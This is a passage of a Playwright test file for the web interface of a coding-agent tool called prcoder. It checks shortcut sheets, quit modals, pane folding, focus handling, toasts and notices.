  await page.keyboard.press('Escape');
  assert.equal(await open(), false);
  // A click on the sheet's padding has the dialog as its target, as a click
  // on the backdrop does; only the backdrop closes it.
  await page.keyboard.press('Alt+Slash');
  const box = await page.$eval('#keys', (d) => { const r = d.getBoundingClientRect(); return { x: r.left, y: r.top, h: r.height }; });
  await page.mouse.click(box.x + 4, box.y + box.h / 2);
  assert.equal(await page.$eval('#keys', (d) => d.open), true, 'a click on the sheet\'s edge leaves it open');
  await page.mouse.click(4, 4);
  assert.equal(await page.$eval('#keys', (d) => d.open), false, 'a click on the backdrop closes it');
});

// The sheet is built from the bindKeys table, so its keys are the table's, and
// they have to be the ones docs/Panes.md lists, in the same order: a key added
// to one and not the other fails here.
// Alt+/ opens it from the terminal, a glance, and Escape hands the focus
// back there; the agent sees none of it.
test('Alt+/ shows every shortcut, from the terminal too, and Escape puts the focus back', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  const shown = () => fresh.$eval('#keys', (d) => d.open);
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+Slash');
  await fresh.waitForFunction(() => document.getElementById('keys').open);
  // newPage is on Linux, so the sheet spells Alt+V as the
  // table does, on a Mac too; keyLabel's ⌥V is the unit test's.
  const documented = readFileSync(new URL('../../docs/Panes.md', import.meta.url), 'utf8')
    .split('\n').map((l) => l.match(/^\| (Alt\+\S+) /)?.[1]).filter(Boolean);
  assert.ok(documented.includes('Alt+/'), 'the table in Panes.md is where this reads it');
  assert.deepEqual(await fresh.$$eval('#keys-list kbd', (els) => els.map((el) => el.textContent)), documented);
  assert.match(await fresh.textContent('#keys-note'), /from the coding agent's terminal too/);
  assert.match(await fresh.textContent('#keys-note'), /as on a US keyboard/, 'a binding is a place, not a character');
  assert.match(await fresh.textContent('#keys-note'), /Hold Alt to see the keys/);
  await fresh.keyboard.press('Escape');
  await fresh.waitForFunction(() => !document.getElementById('keys').open);
  assert.equal(await fresh.evaluate(() => !!document.activeElement?.closest('#term-host')), true, 'focus back in the terminal');
  await settle(fresh);
  assert.equal(typed().length, 0, 'the agent saw neither key');
  // From the page, the same key both ways.
  await fresh.locator('#diff-fold').focus();
  await fresh.keyboard.press('Alt+Slash');
  assert.equal(await shown(), true);
  // The page behind a modal is inert, and so are its keys: a key tried out
  // while reading the sheet does nothing to the panes behind it.
  const before = await openPath(fresh);
  for (const key of ['Alt+KeyJ', 'Alt+KeyX', 'Alt+Equal', 'Alt+KeyG']) await fresh.keyboard.press(key);
  await settle(fresh);
  assert.equal(await openPath(fresh), before, 'no file opened behind the sheet');
  assert.equal(await focusIn(fresh, '#keys'), true, 'nor the focus sent after the terminal');
  await fresh.keyboard.press('Alt+Slash');
  assert.equal(await shown(), false, 'pressed again, it closes');
  await fresh.close();
});

// Quit from the menu is the exit bar's quit: the same question, and afterwards
// the same modal over the whole window, since nothing on the page works once
// prcoder has gone. While it is up the page behind takes no click. Its ✕
// closes it so the page can be copied from, and the panes stay dimmed and the
// tab's title says so. The PTY dies with prcoder, so its socket closes after
// the modal is up: that close must change nothing, and not throw.
test('Quit in the menu asks what the exit bar asks, and then the whole window says prcoder has quit', { skip }, async () => {
  let sock;
  const fresh = await newPage({ pty: (ws) => { sock = ws; } });
  const errors = [];
  fresh.on('pageerror', (e) => errors.push(e.message));
  const asked = [];
  await fresh.route('**/api/quit', (r) => {
    const body = r.request().postDataJSON();
    asked.push(body);
    return r.fulfill({ json: body.force ? { quit: true } : { risk: ['2 uncommitted files'] } });
  });
  fresh.once('dialog', (d) => { asked.push(d.message()); d.accept(); });
  await fresh.click('#menu > summary');
  await fresh.click('#menu-quit');
  await fresh.waitForSelector('#dead:modal');
  assert.equal(await fresh.textContent('#dead-title'), 'prcoder has quit');
  assert.deepEqual(asked, [{}, 'Quit prcoder? 2 uncommitted files.', { force: true }]);
  assert.equal(await fresh.title(), 'prcoder (not running)');
  // What is at a pane's own middle is the modal's backdrop, not the pane.
  const hit = await fresh.evaluate(() => {
    const r = document.getElementById('pr-refresh').getBoundingClientRect();
    return document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2).id;
  });
  assert.equal(hit, 'dead', 'the page behind takes no click');
  await sock.close();
  await settle(fresh);
  assert.deepEqual(errors, []);
  assert.equal(await fresh.isHidden('#term-exit'), true, 'no Start for a prcoder that is not there');
  await fresh.click('#dead-close');
  assert.equal(await fresh.locator('#dead:modal').count(), 0, 'the ✕ closes it');
  // Not handed back to the menu's Quit, hidden in the closed menu, from where
  // it would fall to <body>. Waited on: the dialog's close event, which moves
  // it, is a task of its own.
  await fresh.waitForFunction(() => !!document.activeElement?.closest('#term-host'));
  assert.equal(await fresh.$eval('main', (m) => m.classList.contains('dead')), true, 'the panes stay dimmed');
  assert.equal(await fresh.title(), 'prcoder (not running)');
  await fresh.close();
});

// A prcoder quit from its own terminal, or from another tab, closes this
// tab's socket with QUIT_CODE, and the page locks itself on that alone. Any
// other close is the agent exiting, and gets the exit bar. Locked, the page
// asks nothing more of the server: the clock runs past both the ten-second
// poll on coming back to the tab and the minute's poll, and neither goes out.
test('a socket closed with prcoder\'s quit code gets the modal, and any other close the exit bar', { skip }, async () => {
  let sock;
  const fresh = await newPage({ pty: (ws) => { sock = ws; } });
  await sock.close();
  await fresh.locator('#term-exit').waitFor({ state: 'visible' });
  assert.equal(await fresh.locator('#dead:modal').count(), 0, 'only the agent went');
  await fresh.close();

  const gone = await newPage({ clock: true, pty: (ws) => { sock = ws; } });
  let polls = 0;
  gone.on('request', (q) => { if (q.url().endsWith('/api/status')) polls++; });
  await sock.close({ code: QUIT_CODE, reason: 'prcoder quit' });
  await gone.waitForSelector('#dead:modal');
  assert.equal(await gone.textContent('#dead-title'), 'prcoder has quit');
  assert.equal(await gone.isHidden('#term-exit'), true, 'no Start for a prcoder that is not there');
  // What is left to copy names what went.
  await gone.locator('#term-host .xterm-rows', { hasText: '[prcoder quit]' }).waitFor();
  assert.equal(await gone.locator('#term-host .xterm-rows', { hasText: 'coding agent exited' }).count(), 0);
  // Alt+/ is the one key that fires over a modal, and here it has nothing to list.
  await gone.keyboard.press('Alt+Slash');
  await settle(gone);
  assert.equal(await gone.$eval('#keys', (d) => d.open), false, 'no shortcut sheet over the box');
  await gone.keyboard.press('Escape');
  assert.equal(await gone.locator('#dead:modal').count(), 0, 'Escape closes it, as the ✕ does');
  await gone.waitForFunction(() => !!document.activeElement?.closest('#term-host'));
  await gone.keyboard.press('Alt+Slash');
  await settle(gone);
  assert.equal(await gone.$eval('#keys', (d) => d.open), false, 'nor once it is closed');
  polls = 0;
  await gone.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
  await gone.clock.fastForward(61_000);
  await gone.waitForTimeout(200);
  assert.equal(polls, 0, 'nothing is asked of a server that is gone');
  await gone.close();
});

// A tab whose agent had already exited -- exit bar up, the agent's socket
// closed -- is told of a quit down its own /page socket. Here prcoder sent no
// code, as one that crashed or was killed does not, and the tab went on
// offering a Start that reached nothing. Its poll finds out instead: a fetch
// that gets no answer, with the agent's socket closed, is prcoder gone. With
// that socket open a failed poll is only that, since the socket would say.
test('a tab whose agent had already exited finds prcoder gone from its next poll', { skip }, async () => {
  let sock;
  const p = await newPage({ clock: true, pty: (ws) => { sock = ws; } });
  await p.route('**/api/status', (r) => r.abort('connectionrefused'));
  // Coming back to the tab polls, ten seconds after the last poll at most.
  const poll = async () => {
    await p.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
    await p.clock.fastForward(11_000);
    await settle(p);
  };
  await poll();
  assert.equal(await p.locator('#dead:modal').count(), 0, 'with the socket open, a failed poll is only that');
  await sock.close();
  await p.locator('#term-exit').waitFor({ state: 'visible' });
  await poll();
  await p.waitForSelector('#dead:modal');
  assert.equal(await p.isHidden('#term-exit'), true, 'no Start for a prcoder that is not there');
  await p.close();
});

// A quit while the exit bar is up: the agent's socket is long closed, so the
// quit's QUIT_CODE comes down the page's own, and the page locks at once,
// without waiting for a poll. The server counts that socket as the tab, so
// `prcoder cleanup` does not call a page at the exit bar one nobody has open.
test('a quit while the exit bar is up locks the page from its own socket', { skip }, async () => {
  let sock;
  let own;
  const p = await newPage({ pty: (ws) => { sock = ws; }, pageSocket: (ws) => { own = ws; } });
  await sock.close();
  await p.locator('#term-exit').waitFor({ state: 'visible' });
  assert.equal(await p.locator('#dead:modal').count(), 0, 'only the agent went');
  await own.close({ code: QUIT_CODE, reason: 'prcoder quit' });
  await p.waitForSelector('#dead:modal');
  assert.equal(await p.isHidden('#term-exit'), true, 'no Start for a prcoder that is not there');
  await p.close();
});

// A Start from the exit bar that cannot connect reached no agent, so the
// terminal does not say one exited, and it asks at once whether prcoder is
// still there: if it answers, the bar is back; if not, the box. The mock
// closes the Start's socket as a browser reports a server that is not there:
// never opened, 1006. Not a socket aimed at a closed port: under
// routeWebSocket, Playwright's wrapper reports that one as code 0.
test('a Start that cannot connect asks after prcoder at once', { skip }, async () => {
  let sockets = 0;
  const p = await newPage({ pty: (ws) => (++sockets === 1 ? ws.close() : ws.close({ code: 1006 })) });
  const bar = p.locator('#term-exit');
  await bar.waitFor({ state: 'visible' });
  assert.equal(await p.textContent('#term-exit span'), 'Coding agent has exited.');
  await p.click('#term-start');
  await p.locator('#term-host .xterm-rows', { hasText: '[could not reach prcoder]' }).waitFor();
  await bar.waitFor({ state: 'visible' });
  assert.equal(await p.textContent('#term-exit span'), 'Could not reach prcoder.');
  await settle(p);
  assert.equal(await p.locator('#dead:modal').count(), 0, 'prcoder answered, so it is still there');
  await p.route('**/api/status', (r) => r.abort('connectionrefused'));
  await p.click('#term-start');
  await p.waitForSelector('#dead:modal');
  assert.equal(sockets, 3);
  await p.close();
});

// A button drawn as a glyph -- ✕, ⟳, ▼ -- is read out by a screen reader as
// that glyph, which names no action. Every button on the page, as it first
// renders, has words to be read by: its text, or an aria-label.
test('no button is named by a glyph alone', { skip }, async () => {
  const bare = await page.$$eval('button', (els) => els
    .filter((b) => !b.getAttribute('aria-label') && !/[\p{L}\p{N}]/u.test(b.textContent))
    .map((b) => b.id || b.outerHTML.slice(0, 80)));
  assert.deepEqual(bare, []);
});

// The whole header is the fold, and the ▼ is part of it: a click anywhere on
// the bar toggles it, and a click on the ▼ toggles it once, not once for the
// button and again for the bar. There is no second button at the far end any
// more -- the far end is bar too. Its own page for the same reason as the test
// above.
test('a click anywhere on the terminal\'s header folds and unfolds it, the ▼ included', { skip }, async () => {
  const fresh = await newPage();
  const shown = () => fresh.locator('#term-host').isVisible();
  // A header that changes height as it folds jumps the whole layout.
  const height = () => fresh.$eval('#term > header', (el) => el.getBoundingClientRect().height);
  const open = await height();
  assert.equal(await fresh.locator('#term-min').count(), 0, 'the bar is the button now');

  await fresh.click('#term > header h1');
  assert.equal(await shown(), false, 'the title folds it');
  assert.equal(await height(), open, 'the header should keep its height when folded');
  assert.equal(await fresh.getAttribute('#term-fold', 'aria-expanded'), 'false');
  await fresh.click('#term > header h1');
  assert.equal(await shown(), true, 'and unfolds it');

  const box = await fresh.locator('#term > header').boundingBox();
  await fresh.mouse.click(box.x + box.width - 5, box.y + box.height / 2);
  assert.equal(await shown(), false, 'the far end folds it');
  await fresh.mouse.click(box.x + box.width - 5, box.y + box.height / 2);
  assert.equal(await shown(), true);

  await fresh.click('#term-fold');
  assert.equal(await shown(), false, 'the ▼ toggles once, not once for itself and again for the bar');
  await fresh.click('#term-fold');
  assert.equal(await shown(), true);
  await fresh.close();
});

// Folding the diff is for talking to the agent with the file still named on
// the bar, so the terminal is what takes the room. The bar is busy with
// controls, each of which keeps its own click; the rest of it, ▼ included, is
// the fold. Not stored (nothing is open after a reload), so no reload here.
test('the diff folds to its header, the terminal takes the room, and the two never fold together', { skip }, async () => {
  const fresh = await newPage();
  const height = (sel) => fresh.$eval(sel, (el) => el.getBoundingClientRect().height);
  const shown = () => fresh.locator('#diff-main').isVisible();
  const open = (path) => openFile(fresh, path);
  await open('evil.js');
  const bar = await height('#diff > header');
  const term = await height('#term');

  await fresh.click('#diff > header h1');
  assert.equal(await shown(), false, 'the title folds it');
  assert.equal(await height('#diff'), bar, 'folded, the pane is its header');
  assert.ok(await height('#term') > term, `terminal was ${term}px, is ${await height('#term')}px`);
  assert.equal(await fresh.getAttribute('#diff-fold', 'aria-expanded'), 'false');
  assert.equal(await fresh.locator('#gut-diff').isVisible(), false, 'nothing to drag');
  assert.equal(await fresh.locator('#diff-wrap').isVisible(), false, 'Wrap acts on a body that is not shown');
  await fresh.locator('#diff-fold').focus();   // off the queue input, or Alt+W is typing
  await fresh.keyboard.press('Alt+KeyW');
  assert.equal(await fresh.getAttribute('#diff-wrap', 'aria-pressed'), 'false', 'so Alt+W presses nothing');
  await fresh.locator('#diff-viewed-label').click();   // the label's text, which ticks the box
  assert.equal(await fresh.locator('#diff-viewed').isChecked(), true, 'the controls keep their clicks');
  assert.equal(await shown(), false, 'and do not fold');

  await fresh.click('#diff-fold');
  assert.equal(await shown(), true, 'the ▼ toggles once, not for itself and again for the bar');
  assert.equal(await height('#diff > header'), bar, 'the header keeps its height either way');
  await fresh.click('#diff-path');
  assert.equal(await shown(), false, 'the path folds it');
  await open('app.tsx');
  assert.equal(await shown(), true, 'opening a file unfolds it');
  await fresh.click('#diff-path');
  await open('app.tsx');
  assert.equal(await shown(), true, 'the open one included');

  await fresh.click('#term-fold');
  assert.equal(await fresh.locator('#term-host').isVisible(), false);
  await fresh.click('#diff > header h1');
  assert.equal(await shown(), false);
  assert.equal(await fresh.locator('#term-host').isVisible(), true, 'folding the diff unfolds the terminal');
  assert.equal(await fresh.getAttribute('#term-fold', 'aria-expanded'), 'true');
  await fresh.click('#term-fold');
  assert.equal(await shown(), true, 'and folding the terminal unfolds the diff');
  assert.equal(await fresh.getAttribute('#diff-fold', 'aria-expanded'), 'true');
  await fresh.click('#term-fold');

  await fresh.click('#diff > header h1');
  await fresh.click('#diff-close');
  assert.equal(await fresh.$eval('main', (m) => m.classList.contains('diff-off')), false, 'closing forgets the fold');
  await open('evil.js');
  assert.equal(await shown(), true, 'so the next open is unfolded');
  await fresh.close();
});

// The queue's fold is built and switched off in index.html (Panes.md says
// why), so the shipped page shows no ▼ there and its bar is plain; the page is
// then served with `queue` in the list, which is what turning it on is. Its own
// page: the fold is stored, and the never-last rule needs a folded terminal
// with no diff.
test('the queue folds only when data-folds says so, and never as the last pane open', { skip }, async () => {
  const off = await newPage();
  assert.equal(await off.locator('#queue-fold').isVisible(), false, 'off, there is no ▼');
  await off.click('#queue > header h1');
  assert.equal(await off.locator('#queue-body').isVisible(), true, 'and the bar is not a toggle');
  await off.close();

  // Turned on the way it would be: the page served with `queue` in the list.
  const fresh = await newPage({ folds: 'diff term queue' });
  const shown = () => fresh.locator('#queue-body').isVisible();
  const height = (sel) => fresh.$eval(sel, (el) => el.getBoundingClientRect().height);
  assert.equal(await fresh.locator('#queue-fold').isVisible(), true);
  const bar = await height('#queue > header');
  const term = await height('#term');
  await fresh.click('#queue > header h1');
  assert.equal(await shown(), false, 'on, the title folds it');
  assert.equal(await height('#queue'), bar, 'to its bar');
  assert.ok(await height('#term') > term, `terminal was ${term}px, is ${await height('#term')}px`);
  assert.equal(await fresh.locator('#gut-queue').isVisible(), false, 'nothing to drag');
  await fresh.locator('#queue-input').click();
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'queue-input', 'the input keeps its click');
  assert.equal(await shown(), false);

  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  assert.equal(await shown(), false, 'stored, like the terminal\'s');
  await fresh.click('#queue-fold');
  assert.equal(await shown(), true);

  await fresh.click('#term-fold');
  assert.equal(await fresh.locator('#term-host').isVisible(), false);
  await fresh.click('#queue > header h1');
  assert.equal(await shown(), false);
  assert.equal(await fresh.locator('#term-host').isVisible(), true, 'the last pane open cannot fold away: the terminal comes back');
  await fresh.close();
});

// The never-last rule holds on every way to the all-folded state, not only a
// fold of the queue: folding the terminal with the queue folded, folds stored
// that way and restored on a reload, and a closed diff that was holding the
// room between them. Its own page, for the queue switch and the stored folds.
test('no way in folds every pane: the terminal\'s fold, a reload, a closed diff', { skip }, async () => {
  const fresh = await newPage({ folds: 'diff term queue' });
  const termShown = () => fresh.locator('#term-host').isVisible();
  const queueShown = () => fresh.locator('#queue-body').isVisible();
  const height = (sel) => fresh.$eval(sel, (el) => el.getBoundingClientRect().height);

  await fresh.click('#queue-fold');
  await fresh.click('#term-fold');
  assert.equal(await termShown(), false, 'the fold asked for is the one that holds');
  assert.equal(await queueShown(), true, 'and the queue comes back to take the room');

  await fresh.evaluate(() => { localStorage.setItem('prcoder:term', 'off'); localStorage.setItem('prcoder:queue', 'off'); });
  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  assert.equal(await termShown(), true, 'both stored folded, the terminal comes back on a reload');
  assert.equal(await queueShown(), false, 'and the queue keeps its fold');
  assert.equal(await fresh.evaluate(() => localStorage.getItem('prcoder:term')), 'on', 'stored, so the next reload agrees');

  // With a diff open both may fold, and closing it is what would empty the column.
  await openFile(fresh);
  await fresh.click('#term-fold');
  assert.equal(await termShown(), false);
  assert.equal(await queueShown(), false);
  await fresh.click('#diff-close');
  assert.equal(await termShown(), true, 'closing the diff brings the terminal back');
  assert.equal(await queueShown(), false);

  // Should the rules ever slip, a folded queue is still a bar: style.css's
  // queue-off has to beat the term-off rules that give the queue the room.
  const bar = await height('#queue > header');
  await fresh.evaluate(() => document.querySelector('main').classList.add('term-off'));
  assert.equal(await height('#queue'), bar, 'a folded queue under a folded terminal is its bar');
  await fresh.close();
});

// The bar's path cannot be selected (app.js says why), so ⧉ copies it: from
// the repository root, open or folded, without folding, and a refusal says so.
// The clipboard is a stub: Firefox gives a page no way to read it back, and
// Chromium only with clipboard-read -- which also lets a page write with no
// user activation, so a test granted it would pass a copy a user's browser
// refuses (tools/clipboard-probe.mjs says how a first version was fooled).
// The real writeText on localhost was checked by hand in both engines
// (2026-10-09), and the refusal after a long drag is that probe's to check.
// An init, so it runs in the page: what it wrote is window.copiedText, and
// window.refuseClipboard makes the next write throw the way a browser's
// refusal does.
const stubClipboard = () => {
  window.copiedText = [];
  Object.defineProperty(navigator, 'clipboard', { value: { writeText: async (t) => {
    if (window.refuseClipboard) throw new DOMException('refused', 'NotAllowedError');
    window.copiedText.push(t);
  } } });
};
test('⧉ copies the open file\'s path, folded or not, and says when it cannot', { skip }, async () => {
  const fresh = await newPage({ init: stubClipboard });
  const copied = () => fresh.evaluate(() => window.copiedText);
  await openFile(fresh);
  await fresh.click('#diff-copy');
  assert.deepEqual(await copied(), ['evil.js']);
  assert.equal(await fresh.textContent('#diff-copy'), '✓', 'and says it went');
  assert.equal(await fresh.locator('#diff-main').isVisible(), true, 'a control, not the fold');
  await fresh.waitForFunction(() => document.getElementById('diff-copy').textContent === '⧉');
  await fresh.click('#diff > header h1');
  await fresh.click('#diff-copy');
  assert.deepEqual(await copied(), ['evil.js', 'evil.js'], 'folded too');
  await fresh.evaluate(() => { window.refuseClipboard = true; });
  await fresh.click('#diff-copy');
  await fresh.waitForSelector('#toast:not([hidden])');
  assert.match(await fresh.textContent('#toast'), /not copied/);
  await fresh.close();
});

// A fold hides its pane's body, and the focus with it if it was in there, so
// the ▼ takes it: the key that brings the rest back. dispatchEvent, because a
// real click on the bar would move the focus to <body> itself first.
test('folding a pane with the focus inside hands the focus to its ▼', { skip }, async () => {
  const fresh = await newPage();
  const focused = () => fresh.evaluate(() => document.activeElement.id);
  await openFile(fresh);
  await fresh.locator('#diff-wrap').focus();
  await fresh.dispatchEvent('#diff > header h1', 'click');
  assert.equal(await fresh.locator('#diff-main').isVisible(), false);
  assert.equal(await focused(), 'diff-fold', 'Wrap went with the body');
  await fresh.dispatchEvent('#diff > header h1', 'click');
  await fresh.locator('#diff-viewed').focus();
  await fresh.dispatchEvent('#diff > header h1', 'click');
  assert.equal(await focused(), 'diff-viewed', 'focus on the bar stays where it was');
  await fresh.click('#term-host');
  assert.equal(await fresh.evaluate(() => document.getElementById('term-host').contains(document.activeElement)), true);
  await fresh.dispatchEvent('#term > header h1', 'click');
  assert.equal(await fresh.locator('#term-host').isVisible(), false);
  assert.equal(await focused(), 'term-fold', 'the terminal\'s focus goes to its ▼ too');
  await fresh.close();
});

// Every toast closes on a click, so every one has a ✕, where a close button is
// looked for: the top right corner. After the text, it ended whichever line the
// text wrapped to. It is a pseudo-element, which has no box to measure, so this
// reads the rule -- and that the text is padded clear of it -- for each kind.
test('every toast has its ✕ in the top right corner, clear of the text', { skip }, async () => {
  const fresh = await newPage();
  for (const bad of [false, true]) {
    const x = await fresh.evaluate(async (b) => {
      const { toast } = await import('/ui.js');
      toast('Switched to add-retries (#123). Claude still has the old branch\'s files in mind '
        + '— tell it to re-read anything it had open.', b);
      const el = document.getElementById('toast');
      const after = getComputedStyle(el, '::after');
      return { content: after.content, position: after.position, top: parseFloat(after.top),
        right: parseFloat(after.right), pad: parseFloat(getComputedStyle(el).paddingTop),
        padRight: parseFloat(getComputedStyle(el).paddingRight), fontSize: parseFloat(after.fontSize) };
    }, bad);
    const kind = `bad ${bad}`;
    assert.equal(x.content, '"✕"', kind);
    assert.equal(x.position, 'absolute', kind);
    assert.equal(x.top, x.pad, `level with the first line (${kind})`);
    assert.ok(x.padRight >= x.right + x.fontSize, `text padded ${x.padRight}px, ✕ needs ${x.right + x.fontSize}px (${kind})`);
  }
  await fresh.close();
});

// A toast keeps its message's line breaks: the Switch's refusal for another
// prcoder in the working copy (startOnPr in git.js) is two lines, as the CLI
// prints it, and the toast ran them together into one sentence.
test('a toast keeps its message\'s line breaks', { skip }, async () => {
  const fresh = await newPage();
  const [one, two] = await fresh.evaluate(async () => {
    const { toast } = await import('/ui.js');
    const el = document.getElementById('toast');
    toast('Short.  Lines.', true);
    const one = el.getBoundingClientRect().height;
    toast('Short.\nLines.', true);
    return [one, el.getBoundingClientRect().height];
  });
  assert.ok(two > one * 1.5, `one line ${one}px, two ${two}px`);
  await fresh.close();
});

// A notice that waits is a line in the list over the right-hand panes, not a
// toast: any number at once, the newest first, one per kind, each gone on its
// box or its ✕, and the panes below it moved down rather than covered.
test('notices that wait are lines over the right-hand panes, one per kind, dismissed by the box or the ✕', { skip }, async () => {
  const fresh = await newPage();
  const lines = () => fresh.locator('#notices > li .text').allTextContents();
  const top = () => fresh.$eval('#term', (el) => el.getBoundingClientRect().top);
  assert.equal(await fresh.locator('#notices').isVisible(), false, 'no room taken while it is empty');
  const before = await top();
  await fresh.evaluate(async () => {
    const { notice, toast } = await import('/ui.js');
    notice('first', { kind: 'a' });
    notice('second', { bad: true, link: { href: 'https://example.com/x', text: 'a link' } });
    notice('first again', { kind: 'a' });
    toast('a toast does not take a line down');
  });
  assert.deepEqual(await lines(), ['first again', 'second a link']);
  assert.deepEqual(await fresh.locator('#notices > li').allTextContents(), ['first again✕', 'second a link✕'], 'and nothing else on a line');
  assert.equal(await fresh.getAttribute('#notices a', 'href'), 'https://example.com/x');
  const list = await fresh.$eval('#notices', (el) => el.getBoundingClientRect());
  assert.equal(await top(), before + list.height, 'the terminal starts under the list');
  // The diff's height is measured from under the list, not from the window's
  // top: a nudge of its gutter moves it ten pixels, not ten and the list.
  await openFile(fresh);
  const diff = await fresh.$eval('#diff', (el) => el.getBoundingClientRect().height);
  await fresh.locator('#gut-diff').focus();
  await fresh.keyboard.press('ArrowDown');
  assert.equal(await fresh.$eval('main', (m) => m.style.getPropertyValue('--h-diff')), `${Math.round(diff) + 10}px`);
  await fresh.locator('#diff-close').click();
  await fresh.locator('#notices > li.bad button').click();
  assert.deepEqual(await lines(), ['first again']);
  // click, not check(): the line goes with the tick, and check() waits to read it back.
  await fresh.locator('#notices > li input').click();
  assert.deepEqual(await lines(), []);
  assert.equal(await top(), before);
  await fresh.close();
});

// The list is capped at about four lines and scrolls, so a new line has to
// arrive where the list is being looked at: at the top, scrolled to.
test('a new notice is in view at the top of a list that has been scrolled', { skip }, async () => {
  const fresh = await newPage();
  const list = await fresh.evaluate(async () => {
    const { notice } = await import('/ui.js');
    for (let i = 1; i <= 8; i++) notice(`notice ${i}`);
    const el = document.getElementById('notices');
    el.scrollTop = el.scrollHeight;
    const scrolled = el.scrollTop;
    notice('the newest');
    const box = el.getBoundingClientRect();
    const row = [...el.children].find((l) => l.textContent.includes('the newest')).getBoundingClientRect();
    return { scrolled, seen: row.top >= box.top && row.bottom <= box.bottom };
  });
  assert.ok(list.scrolled > 0, 'the list was long enough to scroll');
  assert.equal(list.seen, true);
  await fresh.close();
});

// Dismissed from the keyboard, a line hands the focus on rather than dropping
// it to <body>: to the same control on the next line, and with none left, to
// the terminal.
test('dismissing a notice from the keyboard keeps the focus in the list, then gives it to the terminal', { skip }, async () => {
  const fresh = await newPage();
  await fresh.evaluate(async () => {
    const { notice } = await import('/ui.js');
    notice('one');
    notice('two');
    notice('three');
  });
  const focus = () => fresh.evaluate(() => {
    const a = document.activeElement;
    const line = a.closest('#notices > li');
    if (line) return `${a.tagName.toLowerCase()} on ${line.querySelector('.text').textContent}`;
    return a.classList.contains('xterm-helper-textarea') ? 'terminal' : a.tagName.toLowerCase();
  });
  await fresh.locator('#notices > li', { hasText: 'three' }).locator('button').focus();
  await fresh.keyboard.press('Enter');
  assert.equal(await focus(), 'button on two', 'the next line\'s ✕');
  await fresh.locator('#notices > li', { hasText: 'one' }).locator('input').focus();
  await fresh.keyboard.press('Space');
  assert.equal(await focus(), 'input on two', 'the last line goes back to the one before');
  await fresh.keyboard.press('Space');
  assert.equal(await fresh.locator('#notices > li').count(), 0);
  assert.equal(await focus(), 'terminal');
  await fresh.close();
});

// A folded terminal hides the textarea the focus went to, and focus() on it
// did nothing, so the last line's dismissal dropped the focus to <body>.
test('dismissing the last notice with the terminal folded gives the focus to its ▼', { skip }, async () => {
  const fresh = await newPage();
  await fresh.locator('#term-fold').click();
  await fresh.evaluate(async () => (await import('/ui.js')).notice('only'));
  await fresh.locator('#notices > li input').focus();
  await fresh.keyboard.press('Space');
  assert.equal(await fresh.locator('#notices > li').count(), 0);
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'term-fold');
  await fresh.close();
});

// A notice of a kind already up replaced it through the dismissal, which moved
// a focus it found on the old line to another line, or into the terminal where
// the next key went to the agent. It stays on the same control of the new line.
test('a notice that replaces one of its kind keeps the focus on the same control', { skip }, async () => {
  const fresh = await newPage();
  const say = (msg, kind) => fresh.evaluate(async ([msg, kind]) => { (await import('/ui.js')).notice(msg, { kind }); }, [msg, kind]);
  await say('switched to a', 'switched');
  await say('other', 'other');
  await fresh.locator('#notices > li[data-kind="switched"] button').focus();
  await say('switched to b', 'switched');
  assert.deepEqual(await fresh.$$eval('#notices > li .text', (ts) => ts.map((t) => t.textContent)), ['switched to b', 'other'], 'and goes to the top, as the newest');
  assert.equal(await fresh.evaluate(() => {
    const a = document.activeElement;
    return `${a.tagName.toLowerCase()} on ${a.closest('#notices > li')?.dataset.kind}`;
  }), 'button on switched');
  // And a replacement leaves a focus that was elsewhere alone.
  await fresh.locator('#notices > li[data-kind="other"] input').focus();
  await say('switched to c', 'switched');
  assert.equal(await fresh.evaluate(() => document.activeElement.closest('#notices > li')?.dataset.kind), 'other');
  await fresh.close();
});

// A tab that had a PTY and loads again has a new session, and the page says
// which kind of load it was (ws.onopen in app.js): a toast for a reload, and
// for the others a notice that waits. The link to keeping tab
// unloaders off prcoder is the part that matters: a reload never gets it, and a
// load that may be the browser's restore always does. Each new page reaches the
// mock socket, which is what opens it and runs onopen.
test('a page loaded again says why the session is new, and links to the fix unless it was a reload', { skip }, async () => {
  const p = await newPage();
  // Whichever is up: the toast, or the list's line about the load.
  const notice = async (label) => {
    const up = '#toast:not([hidden]), #notices > li[data-kind="reloaded"]';
    await p.waitForSelector(up, { timeout: 5000 }).catch(() => assert.fail(`nothing said after ${label}`));
    return p.$eval(up, (el) => ({ text: el.textContent,
      sticky: el.tagName === 'LI', href: el.querySelector('a')?.href ?? null }));
  };
  const ports = 'https://github.com/gaurav/prcoder/blob/main/docs/Ports.md#finding-it-again';

  await p.waitForFunction(() => sessionStorage.getItem('prcoder:pty'));
  assert.equal(await p.locator('#toast').isHidden(), true, 'a first open has nothing to say');
  assert.equal(await p.locator('#notices > li[data-kind="reloaded"]').count(), 0);

  await p.reload();
  let n = await notice('a reload');
  assert.match(n.text, /^Claude was restarted/);
  assert.deepEqual([n.sticky, n.href], [false, null], 'a reload is a toast and has no link');

  // Back to a tab you left, and a fresh navigation to it: neither is a reload,
  // and outside Chrome either may be a restored tab.
  await p.goto(`http://127.0.0.1:${server.address().port}/api/whoami`);
  await p.goBack();
  n = await notice('Back');
  assert.match(n.text, /^This page was loaded again/);
  assert.deepEqual([n.sticky, n.href], [true, ports], 'Back');
  await p.goto(`http://127.0.0.1:${server.address().port}/`);
  n = await notice('a navigation');
  assert.match(n.text, /^This page was loaded again/);
  assert.deepEqual([n.sticky, n.href], [true, ports], 'a navigation');

  // Chrome's own word for it wins over the load being a reload.
  await p.addInitScript(() => Object.defineProperty(document, 'wasDiscarded', { value: true }));
  await p.reload();
  n = await notice('a discard');
  assert.match(n.text, /^The browser unloaded this tab/);
  assert.deepEqual([n.sticky, n.href], [true, ports], 'a discard');
  await p.close();
});

// With no history to read (--no-history, another agent), the ↺ is not drawn
// at all: an ID rule's display outranks `[hidden]`, and once left a bare ↺
// in the header that did nothing.
test('the History button is hidden when there is no history to read', { skip }, async () => {
  const p = await newPage();
  await p.waitForSelector('#queue-input');
  await p.waitForFunction(() => document.querySelector('#queue')?.classList.contains('history-off'));
  assert.equal(await p.locator('#queue-history-toggle').isVisible(), false);
  assert.equal(await p.locator('#queue-history').isVisible(), false);
  await p.close();
});

